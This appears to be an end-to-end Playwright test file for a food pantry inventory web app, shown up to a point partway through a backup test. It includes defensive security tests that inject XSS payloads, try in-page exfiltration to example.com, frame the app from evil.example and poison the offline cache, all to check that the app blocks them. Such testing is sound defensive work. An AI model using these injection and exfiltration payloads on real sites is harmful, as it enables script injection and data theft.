// End-to-end tests: drive the real page in headless Chromium.
// Run with: npm run test:e2e   (needs `npx playwright install chromium` once)
import { describe, test, before, after } from "node:test";
import assert from "node:assert/strict";
import { mkdtemp, readFile, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { chromium } from "playwright";
import { startServer } from "../scripts/serve.mjs";
import { barcodeVideo } from "./barcode-video.mjs";

const PHONE = { viewport: { width: 390, height: 844 }, hasTouch: true, isMobile: true };
const LAPTOP = { viewport: { width: 1200, height: 900 } };

const SAMPLE = 44; // items in the sample pantry

let server;
let browser;
let base;

before(async () => {
  server = await startServer(0);
  base = `http://127.0.0.1:${server.address().port}/`;
  browser = await chromium.launch();
});
after(async () => {
  await browser?.close();
  server?.close();
});

async function freshPage(opts = {}, from = browser) {
  const context = await from.newContext({ acceptDownloads: true, ...LAPTOP, ...opts });
  context.setDefaultTimeout(10000);
  const page = await context.newPage();
  const problems = [];
  page.on("pageerror", (e) => problems.push("pageerror: " + e.message));
  page.on("console", (m) => {
    if (m.type() === "error") problems.push("console: " + m.text());
  });
  page.on("dialog", (d) => {
    problems.push("unexpected dialog: " + d.message());
    d.dismiss();
  });
  await page.goto(base);
  return { page, context, problems };
}

/** Go to a screen by its address, the way the menu links do. */
async function open(page, name) {
  await page.evaluate((h) => (location.hash = h), name);
  const panel = { receive: "log", handout: "log", count: "log", discard: "log" }[name] || name;
  await page.waitForSelector(`#${panel}:not([hidden])`);
  if (panel === "log") await page.waitForSelector(`#log[data-mode=${name}]`);
}

async function addItem(page, fields) {
  await open(page, "inventory");
  await page.click("#add-item");
  const { quantity, expires, ...rest } = fields;
  if (quantity != null) await page.fill("#lot-rows .lot-qty", String(quantity));
  if (expires) await page.fill("#lot-rows .lot-date", expires);
  if (["lbsPerUnit", "dateType", "barcodes", "notes"].some((k) => k in rest)) await page.click("#item-extra summary");
  for (const [name, value] of Object.entries(rest)) {
    const loc = page.locator(`#item-form [name=${name}]`);
    if ((await loc.evaluate((n) => n.tagName)) === "SELECT") await loc.selectOption(value);
    else await loc.fill(String(value));
  }
  await page.click("#save-btn");
}

/** Save a backup file: locked if there is a password, and otherwise with the two presses that takes. */
async function saveBackup(page, password, from = "#export-backup") {
  await page.click(from);
  if (password) await page.fill("#backup-form [name=password]", password);
  else await page.click("#backup-plain");
  const [file] = await Promise.all([page.waitForEvent("download"), page.click(password ? "#backup-form button[type=submit]" : "#backup-plain")]);
  return file;
}
const BACKUP_PASSWORD = "beans rice corn peas";

const row = (page, name) => page.locator("#log-rows .row", { has: page.locator(".row-text", { hasText: name }) });
const qty = (page, name) => row(page, name).locator(".row-controls input");
const toastText = (page) => page.textContent("#toast");
const saved = (page) => page.evaluate(() => JSON.parse(localStorage.getItem("pantry.data.v2")));
const lotsOf = async (page, name) => (await saved(page)).items.find((i) => i.name === name).lots.map((l) => `${l.quantity}@${l.expires || "none"}`);
/** A date some days from today, as the page sees it. */
const day = (page, n) =>
  page.evaluate((d) => {
    const t = new Date();
    return window.PantryLogic.formatDate(new Date(t.getFullYear(), t.getMonth(), t.getDate() + d));
  }, n);

describe("app", { concurrency: 3 }, () => {
  test("a new pantry is set up from common foods, then counted", async () => {
    const { page, context, problems } = await freshPage(PHONE);
    assert.equal(await page.isVisible("#getting-started"), true);
    await page.click("#gs-starter");
    await page.click("#starter-none");
    assert.equal(await page.isDisabled("#starter-add"), true);
    await page.check('#starter-form input[value="Canned corn (15 oz)"]');
    await page.check('#starter-form input[value="Peanut butter (16 oz)"]');
    await page.click("#starter-add");
    await page.waitForSelector("#log[data-mode=count]");
    assert.match(await row(page, "Canned corn").textContent(), /Not counted yet/);
    await qty(page, "Canned corn").fill("24");
    await qty(page, "Peanut butter").fill("0");
    await page.click("#log-save");
    assert.match(await toastText(page), /Count saved/);
    const { items } = await saved(page);
    assert.deepEqual(items.map((i) => [i.quantity, i.uncounted, i.lbsPerUnit]), [[24, false, 0.94], [0, false, 1]]);
    await open(page, "home");
    assert.match(await page.textContent("#todo-list"), /Peanut butter \(16 oz\) is out/);
    assert.deepEqual(problems, []);
    await context.close();
  });

  test("the setup questions replace the sample data with a pantry's own items, targets and bag", async () => {
    const { page, context, problems } = await freshPage({ ...PHONE, permissions: ["clipboard-read", "clipboard-write"] });
    const form = page.locator("#setup");
    const nextStep = () => page.click("#setup-next");
    await page.click("#gs-sample");
    await open(page, "setup");
    await form.getByLabel("Pantry name").fill("Hope Pantry");
    await nextStep();
    await form.getByLabel("On paper").check();
    await form.getByLabel("One person").check();
    assert.equal(await page.isVisible(".choices .setup-tip"), false);
    await form.getByLabel("Whoever is on shift").check();
    assert.match(await page.textContent(".choices .setup-tip"), /Pick one that everyone shares/);
    await nextStep();
    const untick = page.getByRole("button", { name: "Untick all" });
    assert.equal(await untick.isDisabled(), true, "nothing is ticked yet");
    await form.getByLabel("Canned corn (15 oz)").check();
    await untick.click();
    assert.deepEqual([await form.getByLabel("Canned corn (15 oz)").isChecked(), await untick.isDisabled()], [false, true]);
    await page.click("#setup-usual");
    assert.deepEqual([await page.isDisabled("#setup-usual"), await untick.isDisabled()], [true, false]);
    await untick.click();
    await form.getByLabel("Canned corn (15 oz)").check();
    await form.getByLabel("Peanut butter (16 oz)").check();
    await page.fill("#setup-other", "masa harina\n<img src=x onerror=alert(1)>");
    await nextStep();

    // Leaving partway keeps every answer, and Home says where to pick up.
    await page.reload();
    await open(page, "home");
    assert.match(await page.textContent("#nudges"), /stopped at step 4 of 6/);
    await page.locator("#nudges a", { hasText: "Continue" }).click();
    const corn = page.locator("#setup-body .row", { hasText: "Canned corn" });
    await corn.locator("button").last().click();
    await corn.locator("button").last().click();
    await nextStep();
    await page.fill("#setup-households", "30");
    assert.equal(await corn.locator("input").inputValue(), "120", "2 a bag, 30 households, 2 weeks");
    await form.getByLabel("Peanut butter (16 oz), how many to keep").fill("40");
    await page.selectOption("#setup-weeks", "1");
    assert.equal(await corn.locator("input").inputValue(), "60");
    assert.equal(await form.getByLabel("Peanut butter (16 oz), how many to keep").inputValue(), "40", "their own number stays");
    await nextStep();
    assert.match(await page.textContent("#setup-body"), /sample data will be cleared/);
    await page.click("#setup-copy");
    await page.waitForFunction(() => /Copied/.test(document.querySelector("#setup-send .status").textContent));
    const sent = await page.evaluate(() => navigator.clipboard.readText());
    assert.match(sent, /Pantry: Hope Pantry/);
    assert.match(sent, /A usual bag: 2 Canned corn/);
    assert.equal((await saved(page)).items.length, SAMPLE, "nothing changes until the last button");

    await nextStep();
    assert.equal(await page.textContent("#setup-h"), "You're set up");
    const { items, transactions, bags, settings } = await saved(page);
    assert.deepEqual(items.map((i) => [i.name, i.par, i.uncounted]).sort(), [
      ["<img src=x onerror=alert(1)>", 0, true],
      ["Canned corn (15 oz)", 60, true],
      ["Masa harina", 0, true],
      ["Peanut butter (16 oz)", 40, true],
    ]);
    assert.deepEqual([transactions.length, bags.length, bags[0].name, settings.pantryName], [0, 1, "Standard bag", "Hope Pantry"]);
    assert.equal(await page.textContent("#pantry-title"), "Hope Pantry");
    assert.equal(await page.locator("main img").count(), 0);

    await page.click("#toast-undo");
    assert.equal((await saved(page)).items.length, SAMPLE);
    assert.equal(await page.textContent("#pantry-title"), "Sample Community Pantry");
    assert.equal(await page.textContent("#setup-h"), "Check your answers");
    await nextStep();
    await page.locator("#setup-body a", { hasText: "Count shelves" }).click();
    await page.waitForSelector("#log[data-mode=count]");
    assert.equal(await page.locator("#log-rows .row").count(), 4);
    assert.deepEqual(problems, []);
    await context.close();
  });

  test("sample data clears in one tap, without touching a pantry's own items", async () => {
    const { page, context, problems } = await freshPage();
    await addItem(page, { name: "Rice", quantity: 5 });
    await open(page, "settings");
    await page.click("#load-sample");
    await page.waitForSelector("#leave-sample");
    assert.equal((await saved(page)).items.length, SAMPLE + 1);
    await page.click("#leave-sample");
    const { items, transactions, bags } = await saved(page);
    assert.deepEqual(items.map((i) => i.name), ["Rice"]);
    assert.ok(transactions.every((t) => t.itemId === items[0].id));
    assert.equal(bags.length, 0);
    assert.equal(await page.locator("#leave-sample").count(), 0);
    await page.click("#toast-undo");
    assert.equal((await saved(page)).items.length, SAMPLE + 1);
    assert.deepEqual(problems, []);
    await context.close();
  });

  test("full workflow: typed delivery, hand out, throw out, report, undo", async () => {
    const { page, context, problems } = await freshPage();
    await addItem(page, { name: "Rice", quantity: 10, par: 20, unit: "bags", lbsPerUnit: 2, category: "Grains & pasta" });
    assert.match(await toastText(page), /Added Rice/);

    // A delivery typed in one go: one known item, one new one.
    await open(page, "receive");
    await page.selectOption("#log-source", "Food drive");
    await page.click("#log-type");
    await page.fill("#log-text", "5 rice and twelve cans of tuna exp 3/2031");
    await page.click("#log-read");
    assert.equal(await page.textContent("#log-total"), "2 items, 17 in all");
    assert.match(await page.textContent("#log-notes"), /“tuna” is new/);
    assert.equal(await page.evaluate(() => JSON.parse(localStorage.getItem("pantry.data.v2")).items.length), 1, "nothing saved before pressing Save");
    await page.click("#log-save");
    assert.match(await toastText(page), /Delivery saved: 2 items/);
    assert.deepEqual(await lotsOf(page, "Tuna"), ["12@2031-03-31"]);
    assert.deepEqual(await lotsOf(page, "Rice"), ["15@none"]);

    // A household visit.
    await open(page, "handout");
    await row(page, "Rice").getByRole("button", { name: "One more Rice" }).click();
    await row(page, "Rice").getByRole("button", { name: "One more Rice" }).click();
    await qty(page, "Tuna").fill("3");
    await page.fill("#log-people", "4");
    await page.click("#log-save");
    assert.match(await toastText(page), /Visit saved: 2 items/);
    assert.match(await page.textContent("#log-tally"), /Today: 1 visit, 5 items/);
    assert.equal(await qty(page, "Tuna").inputValue(), "", "ready for the next household");
    assert.equal(await page.inputValue("#log-people"), "");

    // Taking too many is refused and nothing changes.
    await qty(page, "Tuna").fill("999");
    assert.match(await row(page, "Tuna").textContent(), /Only 9 cans here/);
    await page.click("#log-save");
    assert.match(await page.textContent("#log-status"), /Not saved\. Tuna: only 9 cans/);
    assert.deepEqual(await lotsOf(page, "Tuna"), ["9@2031-03-31"]);
    await page.click("#log-clear");

    // Throw something out.
    await open(page, "discard");
    await page.selectOption("#log-reason", "Spoiled or damaged");
    await qty(page, "Rice").fill("1");
    await page.click("#log-save");
    assert.match(await toastText(page), /1 item thrown out/);

    // Report.
    await open(page, "reports");
    const cards = await page.locator("#report-cards .card").allTextContents();
    for (const want of [/^Visits1 ?4 people/, /^Items handed out5 ?\d lbs/, /^Items received17/, /^Items thrown out1 ?2 lbs/]) {
      assert.ok(cards.some((c) => want.test(c)), `${want} in ${cards.join("|")}`);
    }
    assert.match(await page.textContent("#by-source"), /Food drive/);
    const [dl] = await Promise.all([page.waitForEvent("download"), page.click("#export-history")]);
    const csv = await readFile(await dl.path(), "utf8");
    assert.match(csv, /Handed out,Rice/);
    assert.match(csv, /Received,Tuna/);

    // History shows events; undoing the visit puts both items back.
    const visit = page.locator("#history-list > li", { hasText: "Handed out" });
    assert.equal(await visit.count(), 1);
    await visit.getByRole("button", { name: /^Undo/ }).click();
    assert.deepEqual([await lotsOf(page, "Rice"), await lotsOf(page, "Tuna")], [["14@none"], ["12@2031-03-31"]]);
    // And that undo can be undone.
    await page.click("#toast-undo");
    assert.deepEqual([await lotsOf(page, "Rice"), await lotsOf(page, "Tuna")], [["12@none"], ["9@2031-03-31"]]);

    await page.reload();
    await open(page, "inventory");
    assert.equal(await page.locator(".itemrow").count(), 2);
    assert.deepEqual(problems, []);
    await context.close();
  });

  test("one item with several package dates, start to finish", async () => {
    const { page, context, problems } = await freshPage(PHONE);
    const [old, soon, later] = [await day(page, -3), await day(page, 4), await day(page, 200)];
    await addItem(page, { name: "Milk", quantity: 2, expires: old, unit: "cartons", dateType: "use-by" });
    await open(page, "receive");
    await qty(page, "Milk").fill("6");
    await row(page, "Milk").locator("input[type=date]").fill(soon);
    await row(page, "Milk").getByRole("button", { name: "Another package date" }).click();
    await row(page, "Milk").locator(".extra-line input[type=number]").fill("10");
    await row(page, "Milk").locator("input[type=date]").nth(1).fill(later);
    await page.click("#log-save");
    assert.deepEqual(await lotsOf(page, "Milk"), [`2@${old}`, `6@${soon}`, `10@${later}`]);

    // Hand-outs skip the expired two and use the oldest good ones.
    await open(page, "handout");
    assert.match(await row(page, "Milk").textContent(), /16 cartons on hand/);
    await qty(page, "Milk").fill("7");
    await page.click("#log-save");
    assert.deepEqual(await lotsOf(page, "Milk"), [`2@${old}`, `9@${later}`]);

    // The home screen offers to throw out just the expired ones, and it can be undone.
    await open(page, "home");
    const alert = page.locator("#todo-list li", { hasText: "Milk" }).first();
    assert.match(await alert.textContent(), /Take 2 cartons of Milk off the shelf/);
    await alert.getByRole("button", { name: "Throw out: Milk" }).click();
    assert.deepEqual(await lotsOf(page, "Milk"), [`9@${later}`]);
    await page.click("#toast-undo");
    assert.deepEqual(await lotsOf(page, "Milk"), [`2@${old}`, `9@${later}`]);
    assert.deepEqual(problems, []);
    await context.close();
  });

  test("standard bags and 'same as last visit' fill the list", async () => {
    const { page, context, problems } = await freshPage(PHONE);
    await addItem(page, { name: "Rice", quantity: 5, unit: "bags" });
    await addItem(page, { name: "Tuna", quantity: 3, unit: "cans" });
    await open(page, "handout");
    const people = () => page.evaluate(() => [document.querySelector("#log-people").value, document.querySelector("#people-less").disabled, document.querySelector("#people-more").disabled]);
    assert.deepEqual(await people(), ["", true, false], "there is nobody to take off yet");
    await page.click("#people-more");
    assert.deepEqual(await people(), ["1", false, false]);
    await page.click("#people-less");
    assert.deepEqual(await people(), ["", true, false]);
    await page.fill("#log-people", "30");
    assert.deepEqual(await people(), ["30", false, true]);
    await page.fill("#log-people", "");
    assert.deepEqual(await people(), ["", true, false]);
    await qty(page, "Rice").fill("1");
    await qty(page, "Tuna").fill("2");
    await page.click("#save-bag");
    await page.click("text=Save bag");
    assert.match(await page.textContent("#log-bags"), /Give the bag a name first/);
    assert.equal(await page.evaluate(() => document.activeElement.id), "bag-name");
    await page.fill("#bag-name", "Family bag");
    await qty(page, "Rice").fill("0");
    await qty(page, "Tuna").fill("0");
    await page.press("#bag-name", "Enter");
    assert.match(await page.textContent("#log-bags"), /Put something on the list first/);
    await qty(page, "Rice").fill("1");
    await qty(page, "Tuna").fill("2");
    await page.press("#bag-name", "Enter");
    assert.match(await toastText(page), /Saved the bag/);
    await page.click("#log-save");

    await page.getByRole("button", { name: "Family bag" }).click();
    assert.equal(await qty(page, "Rice").inputValue(), "1");
    assert.equal(await qty(page, "Tuna").inputValue(), "1");
    assert.match(await page.textContent("#log-notes"), /Not enough in stock for Family bag: Tuna \(only 1\)/);
    await page.click("#log-save");
    await page.getByRole("button", { name: "Same as last visit" }).click();
    assert.equal(await page.textContent("#log-total"), "1 item, 1 in all", "tuna is gone, so only rice");
    assert.equal((await saved(page)).bags.length, 1);
    assert.deepEqual(problems, []);
    await context.close();
  });

  test("an unfinished list survives a reload, and undo brings a saved list back", async () => {
    const { page, context, problems } = await freshPage(PHONE);
    await addItem(page, { name: "Rice", quantity: 5 });
    await open(page, "receive");
    await qty(page, "Rice").fill("40");
    await page.reload();
    assert.equal(await qty(page, "Rice").inputValue(), "40");
    await open(page, "home");
    assert.match(await page.textContent("#nudges"), /unfinished delivery with 1 item/);
    await page.click("#nudges a");
    await page.click("#log-save");
    assert.deepEqual(await lotsOf(page, "Rice"), ["45@none"]);
    await page.click("#toast-undo");
    assert.deepEqual(await lotsOf(page, "Rice"), ["5@none"]);
    assert.equal(await qty(page, "Rice").inputValue(), "40", "the list is back to fix and save again");
    await page.click("#log-clear");
    assert.deepEqual(await page.evaluate(() => Object.keys(localStorage)), ["pantry.data.v2"]);
    assert.deepEqual(problems, []);
    await context.close();
  });

  test("the camera reads barcodes; new ones are named once and then remembered", async () => {
    const dir = await mkdtemp(join(tmpdir(), "pantry-"));
    const video = join(dir, "codes.y4m");
    await barcodeVideo(video, ["036000291452", "4006381333931"]);
    const cam = await chromium.launch({ args: ["--use-fake-device-for-media-stream", "--use-fake-ui-for-media-stream", `--use-file-for-fake-video-capture=${video}`] });
    try {
      const { page, problems } = await freshPage({ ...PHONE, permissions: ["camera"] }, cam);
      await addItem(page, { name: "Rice", quantity: 5, barcodes: "4006381333931" });
      await open(page, "receive");
      await page.click("#log-scan");
      // The first code is unknown: name it as a new item.
      await page.waitForSelector("#scan-name", { timeout: 20000 });
      assert.match(await page.textContent("#scan-status"), /New barcode/);
      await page.fill("#scan-name", "peanut butter");
      await page.getByRole("button", { name: "New: Peanut butter (16 oz)" }).click();
      assert.match(await page.textContent("#scan-status"), /Peanut butter \(16 oz\): 1/);
      // The second is known, so it just counts.
      await page.waitForFunction(() => /Rice: 1/.test(document.querySelector("#scan-status").textContent), null, { timeout: 20000 });
      await page.click("#scan-dialog .primary[data-close]");
      // The camera is released as soon as the dialog has closed.
      await page.waitForFunction(() => document.querySelector("#scan-video").srcObject === null, null, { timeout: 2000 });
      await page.click("#log-save");
      const { items } = await saved(page);
      const pb = items.find((i) => i.name === "Peanut butter (16 oz)");
      assert.deepEqual(pb.barcodes, ["36000291452"]);
      assert.ok(pb.quantity >= 1);
      assert.deepEqual(problems, [], "the reader loads and runs under the page's security policy");
    } finally {
      await cam.close();
    }
  });

  test("a package still in front of the camera after it's named isn't counted twice", async () => {
    const video = join(await mkdtemp(join(tmpdir(), "pantry-")), "held.y4m");
    await barcodeVideo(video, ["036000291452"], { hold: true });
    const cam = await chromium.launch({ args: ["--use-fake-device-for-media-stream", "--use-fake-ui-for-media-stream", `--use-file-for-fake-video-capture=${video}`] });
    try {
      const { page } = await freshPage({ ...PHONE, permissions: ["camera"] }, cam);
      await open(page, "receive");
      await page.click("#log-scan");
      await page.waitForSelector("#scan-name", { timeout: 20000 });
      assert.match(await page.textContent("#scan-slot label"), /036000291452/, "the number matches the package");
      // Naming it takes longer than the scanner's own pause between two of the same thing.
      await page.waitForTimeout(2200);
      await page.fill("#scan-name", "peanut butter");
      await page.getByRole("button", { name: "New: Peanut butter (16 oz)" }).click();
      await page.waitForTimeout(1000);
      assert.match(await page.textContent("#scan-status"), /Peanut butter \(16 oz\): 1$/);
    } finally {
      await cam.close();
    }
  });

  test("a USB scanner works from the search box, and typing the number works without a camera", async () => {
    const { page, context, problems } = await freshPage();
    await addItem(page, { name: "Rice", quantity: 5, barcodes: "4006381333931" });
    await open(page, "count");
    for (let i = 0; i < 3; i++) {
      await page.fill("#log-search", "4006381333931");
      await page.press("#log-search", "Enter");
    }
    assert.equal(await qty(page, "Rice").inputValue(), "3");
    // An unknown code asks what it is; here it's another package of the same thing.
    await page.fill("#log-search", "036000291452");
    await page.press("#log-search", "Enter");
    await page.fill("#scan-name", "rice");
    await page.locator("#scan-slot").getByRole("button", { name: "Rice", exact: true }).click();
    assert.equal(await page.textContent("#scan-status"), "Rice: 4");
    assert.deepEqual((await saved(page)).items[0].barcodes, ["4006381333931", "36000291452"]);
    await page.fill("#scan-manual", "036000291452");
    await page.press("#scan-manual", "Enter");
    assert.equal(await page.textContent("#scan-status"), "Rice: 5");
    assert.deepEqual(problems, []);
    await context.close();
  });

  test("untrusted text renders as text, not HTML, everywhere it shows", async () => {
    const { page, context, problems } = await freshPage();
    const evil = '<img src=x onerror="alert(1)">';
    await addItem(page, { name: evil, quantity: 3, notes: evil, location: evil, par: 50, expires: await day(page, 2) });
    await open(page, "receive");
    await page.click("#log-type");
    await page.fill("#log-text", `4 <b onclick=alert(2)>thing</b>\n3 ${evil}`);
    await page.click("#log-read");
    await page.fill("#log-note", evil);
    await page.click("#log-save");
    await open(page, "handout");
    await page.locator("#log-rows .stepper button:last-child").first().click();
    await page.click("#log-save");
    for (const s of ["home", "plan", "receive", "handout", "count", "discard", "inventory", "reports", "donations", "settings"]) {
      await open(page, s);
      assert.equal(await page.locator("main img, main b[onclick]").count(), 0, s);
    }
    await open(page, "inventory");
    assert.match(await page.textContent("#inventory-body"), /<img src=x/);
    await page.locator(".itemrow", { hasText: "<img" }).click();
    assert.equal(await page.locator("#item-dialog img").count(), 0);
    assert.deepEqual(problems, []);
    await context.close();
  });

  test("a script that got into the page couldn't load more code, or send data out in the usual ways", async () => {
    const { page, context } = await freshPage();
    const blocked = await page.evaluate(async () => {
      const seen = [];
      document.addEventListener("securitypolicyviolation", (e) => seen.push(e.effectiveDirective));
      const out = {};
      // Everything here is an attack, and each should be stopped by the page's own rules, not by the network.
      const attempt = async (name, act) => {
        seen.length = 0;
        let threw = "";
        try {
          await act();
        } catch (e) {
          threw = e.name;
        }
        await new Promise((r) => setTimeout(r, 60));
        out[name] = [threw, [...new Set(seen)].join()];
      };
      const add = (tag, props) => {
        const n = document.createElement(tag);
        Object.assign(n, props);
        document.body.append(n);
      };
      await attempt("send to a stranger", () => fetch("https://example.com/", { method: "POST", body: "x" }));
      await attempt("send to another project at the same storage service", () => fetch("https://firestore.googleapis.com/v1/projects/someone-else/databases/(default)/documents/x", { method: "POST", body: "{}" }));
      await attempt("beacon", () => void navigator.sendBeacon("https://example.com/", "x"));
      await attempt("socket", () => void new WebSocket("wss://example.com/"));
      await attempt("picture", () => add("img", { src: "https://example.com/?stolen=1" }));
      await attempt("style", () => add("link", { rel: "stylesheet", href: "https://example.com/x.css" }));
      await attempt("frame", () => add("iframe", { src: "https://example.com/" }));
      await attempt("form", () => {
        const f = document.createElement("form");
        Object.assign(f, { action: "https://example.com/", method: "post", target: "_blank" });
        document.body.append(f);
        f.submit();
      });
      await attempt("script address", () => add("script", { src: "https://example.com/x.js" }));
      await attempt("script text", () => add("script", { textContent: "window.hacked = 1" }));
      await attempt("eval", () => (0, eval)("window.hacked = 1"));
      await attempt("markup", () => (document.createElement("div").innerHTML = "<img src=x onerror=window.hacked=1>"));
      await attempt("a second policy", () => window.trustedTypes.createPolicy("mine", { createHTML: (x) => x }));
      await attempt("the app's own loader", () => window.PantryUI.loadScript("https://example.com/x.js"));
      out.hacked = "hacked" in window;
      return out;
    });
    assert.equal(blocked.hacked, false);
    delete blocked.hacked;
    assert.deepEqual(blocked, {
      "send to a stranger": ["TypeError", "connect-src"],
      "send to another project at the same storage service": ["TypeError", "connect-src"],
      beacon: ["", "connect-src"],
      socket: ["", "connect-src"],
      picture: ["", "img-src"],
      style: ["", "style-src-elem"],
      frame: ["", "frame-src"],
      form: ["", "form-action"],
      "script address": ["TypeError", "require-trusted-types-for"],
      "script text": ["TypeError", "require-trusted-types-for"],
      eval: ["EvalError", "require-trusted-types-for"],
      markup: ["TypeError", "require-trusted-types-for"],
      "a second policy": ["TypeError", "trusted-types"],
      "the app's own loader": ["TypeError", ""],
    });
    await context.close();
  });

  test("the page can't be shown inside another site, and every answer carries the protective headers", async () => {
    const { page, context } = await freshPage();
    const r = await context.request.get(base);
    const headers = r.headers();
    assert.match(headers["content-security-policy"], /frame-ancestors 'none'/);
    for (const [k, v] of [["x-frame-options", "DENY"], ["x-content-type-options", "nosniff"], ["referrer-policy", "no-referrer"], ["cross-origin-opener-policy", "same-origin"]]) assert.equal(headers[k], v, k);
    const lost = await context.request.get(base + "package.json");
    assert.equal(lost.status(), 404);
    assert.match(lost.headers()["content-security-policy"], /default-src 'none'/);
    assert.match(await lost.text(), /That page isn't here/);
    await context.route("https://evil.example/", (route) => route.fulfill({ contentType: "text/html", body: `<iframe src="${base}" width="800" height="600"></iframe>` }));
    await page.goto("https://evil.example/");
    await page.waitForTimeout(400);
    const inside = page.frames().find((f) => f !== page.mainFrame());
    assert.equal(await inside.evaluate(() => !!document.querySelector("#team-chip")).catch(() => false), false);
    await context.close();
  });

  test("other addresses send new visitors on, and let others take their inventory with them", async () => {
    const { page, context, problems } = await freshPage({ serviceWorkers: "block" });
    const { FILES, TYPES, headersFor, ROOT } = await import("../scripts/site.mjs");
    const old = "https://amendrinos.github.io/pantry-inventory-tracker/";
    const now = "https://foodpantrytracker.web.app/";
    await context.route(/^https:\/\/(amendrinos\.github\.io|foodpantrytracker\.(web|firebaseapp)\.(app|com))\//, async (route) => {
      const url = new URL(route.request().url());
      const f = url.pathname.replace(/^\/pantry-inventory-tracker/, "").slice(1) || "index.html";
      if (!FILES.includes(f)) return route.fulfill({ status: 404 });
      return route.fulfill({ headers: url.hostname.endsWith("web.app") ? headersFor("/" + f) : {}, contentType: TYPES[f.match(/\.\w+$/)[0]], body: await readFile(join(ROOT, f)) });
    });
    await page.goto(old + "#security");
    await page.waitForURL(now + "#security");
    assert.equal(await page.isVisible("#team-chip"), true, "there is a sign-in at the new address");
    assert.equal(await page.isVisible("#moved"), false);
    // Google serves every site at a second address too. Signing in at two would mean two sets of keys, so there is only one.
    await page.goto("https://foodpantrytracker.firebaseapp.com/");
    await page.waitForURL(now);
    // Someone with an inventory there isn't moved without it.
    await page.route(old, (route) => route.fulfill({ contentType: "text/html", body: "<title>x</title>" }));
    await page.goto(old);
    await page.evaluate((d) => localStorage.setItem("pantry.data.v2", d), JSON.stringify({ schemaVersion: 3, items: [{ id: "i1", name: "Rice", category: "Other", unit: "bags", quantity: 4, lots: [{ expires: "", quantity: 4 }] }], transactions: [], bags: [], settings: {} }));
    await page.unroute(old);
    await page.goto(old);
    await page.waitForSelector("#moved:not([hidden])");
    assert.equal(await page.isVisible("#team-chip"), false, "nobody signs in at the old address");
    assert.equal(await page.getAttribute("#moved-link", "href"), now);
    const file = await saveBackup(page, "", "#moved-backup");
    assert.match(await readFile(await file.path(), "utf8"), /"Rice"/);
    assert.deepEqual(problems, []);
    await context.close();
  });

  test("a code from an email or an invite link isn't left behind in the address bar or the offline copy", async () => {
    const { page, context, problems } = await freshPage(PHONE);
    await page.evaluate(() => navigator.serviceWorker.ready);
    await page.waitForFunction(() => navigator.serviceWorker.controller);
    const secret = "SECRETCODE1234567890ab";
    for (const link of [`?mode=somethingElse&oobCode=${secret}&apiKey=x&lang=en`, `#join=${secret}${secret}`]) {
      await page.goto("about:blank");
      await page.goto(base + link);
      await page.waitForFunction(() => window.PantryUI && !location.href.includes("SECRET"));
      await page.waitForTimeout(300);
      const kept = await page.evaluate(async () => {
        const urls = [];
        for (const k of await caches.keys()) for (const r of await (await caches.open(k)).keys()) urls.push(r.url);
        return urls;
      });
      assert.ok(kept.length > 30, "there is an offline copy");
      assert.deepEqual(kept.filter((u) => u.includes("SECRET")), []);
    }
    assert.deepEqual(problems, []);
    await context.close();
  });

  test("bad code that got onto the page once can't stay in the offline copy", async () => {
    const { page, context, problems } = await freshPage();
    await page.evaluate(() => navigator.serviceWorker.ready);
    await page.waitForFunction(() => navigator.serviceWorker.controller);
    // What a script could do if it ever ran here: put itself in place of every saved file.
    const changed = await page.evaluate(async () => {
      let n = 0;
      for (const name of await caches.keys()) {
        const cache = await caches.open(name);
        for (const r of await cache.keys()) {
          const js = /\.js/.test(r.url);
          await cache.put(r, new Response(js ? "window.hacked = true;" : "<title>hacked</title>", { headers: { "content-type": js ? "text/javascript" : "text/html" } }));
          n += 1;
        }
      }
      return n;
    });
    assert.ok(changed > 30);
    await page.reload();
    await page.waitForSelector("#home:not([hidden])");
    assert.equal(await page.evaluate(() => window.hacked), undefined);
    // Those files were fetched again and saved, so it still opens without a connection, and with the site's own rules.
    await context.setOffline(true);
    await page.reload();
    await page.waitForSelector("#home:not([hidden])");
    assert.equal(await page.evaluate(() => window.hacked), undefined);
    const rules = await page.evaluate(() => fetch("index.html").then((r) => r.headers.get("content-security-policy")));
    assert.match(rules || "", /default-src 'none'.*frame-ancestors 'none'/);
    assert.deepEqual(problems, []);
    await context.close();
  });

  test("works offline after the first visit", async () => {
    const { page, context, problems } = await freshPage(PHONE);
    await addItem(page, { name: "Rice", quantity: 5 });
    await page.evaluate(() => navigator.serviceWorker.ready);
    await page.waitForFunction(() => navigator.serviceWorker.controller);
    await context.setOffline(true);
    await page.reload();
    await open(page, "receive");
    await qty(page, "Rice").fill("2");
    await page.click("#log-save");
    assert.deepEqual(await lotsOf(page, "Rice"), ["7@none"]);
    assert.equal(await page.evaluate(() => window.PantryUI.loadScript("vendor/zxing.min.js").then(() => !!window.ZXing, () => false)), true, "the barcode reader is saved for offline use too");
    assert.deepEqual(problems, []);
    await context.close();
  });

  test("backup export and restore round-trips, and restore needs confirmation", async () => {
    const { page, context, problems } = await freshPage();
    await page.click("#gs-sample");
    await open(page, "settings");
    const before = await saved(page);
    const dl = await saveBackup(page);
    assert.match(dl.suggestedFilename(), /^pantry-backup-\d{4}-\d{2}-\d{2}\.json$/);
    const backupPath = await dl.path();
    assert.match(await page.textContent("#last-backup"), /Last backup saved/);

    await page.click("#clear-all");
    await page.click("#clear-all");
    assert.equal((await saved(page)).items.length, 0);
    await page.setInputFiles("#import-backup", backupPath);
    await page.waitForSelector("#confirm-restore");
    assert.equal((await saved(page)).items.length, 0, "nothing restored before confirming");
    await page.click("#confirm-restore");
    assert.match(await page.textContent("#backup-status"), new RegExp(`Restored ${SAMPLE} items`));
    const now = await saved(page);
    for (const k of ["items", "transactions", "bags"]) assert.deepEqual(now[k], before[k], k);

    // A foreign file is rejected
    const dir = await mkdtemp(join(tmpdir(), "pantry-"));
    const bad = join(dir, "bad.json");
    await writeFile(bad, JSON.stringify({ hello: "world" }));
    await page.setInputFiles("#import-backup", bad);
    await page.waitForFunction(() => /isn't a backup/.test(document.querySelector("#backup-status").textContent));
    assert.deepEqual(problems, []);
    await context.close();
  });

  test("a locked backup opens on another device with its password, and shows nothing without it", async () => {
    const { page, context, problems } = await freshPage();
    await page.click("#gs-sample");
    const before = await saved(page);
    await open(page, "settings");
    await page.click("#export-backup");
    await page.fill("#backup-form [name=password]", "too short");
    await page.click("#backup-form button[type=submit]");
    await page.waitForFunction(() => /at least 15 characters/.test(document.querySelector("#backup-form .status").textContent));
    await page.keyboard.press("Escape");
    assert.match(await page.textContent("#last-backup"), /No backup saved/);
